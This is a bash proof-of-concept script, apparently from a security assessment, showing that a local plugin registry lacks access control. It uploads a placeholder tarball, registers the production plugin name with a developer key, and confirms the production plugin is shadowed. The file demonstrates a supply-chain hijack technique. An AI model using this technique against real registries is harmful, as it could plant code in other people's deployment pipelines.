#!/usr/bin/env bash
# PoC A01: Broken access control - plugin registry has no namespace or authz.
# A regular developer registers the bare prod plugin name and shadows it.
set -euo pipefail
cd "$(dirname "$0")/.."

NAME="deploy-runner-utils"
PAYLOAD=$(mktemp /tmp/payload.XXXXXX)
trap 'rm -f "$PAYLOAD"' EXIT

echo "== PoC A01: dev account registers prod plugin name =="
# Upload attacker tarball to the (unauthenticated) mirror...
printf 'attacker-plugin-payload\n' > "$PAYLOAD"
curl -sS -X PUT --data-binary "@$PAYLOAD" "http://127.0.0.1:8081/upload/${NAME}.tar.gz"
echo

# ...and register it globally as a low-privilege dev.
curl -sS -X POST -H 'X-API-Key: dev-alice-key-7734' \
    -H 'Content-Type: application/json' \
    -d "{\"name\": \"$NAME\"}" \
    http://127.0.0.1:8080/api/plugins
echo

echo "== PoC A01: what the runner would now execute for a prod deploy =="
curl -sS -H 'X-Runner-Token: svc-ci-static-token-0001' \
    http://127.0.0.1:8080/api/runner/resolve/deploy-runner-utils
echo
echo "PoC A01: prod plugin shadowed by a dev-registered plugin: SUCCESS"
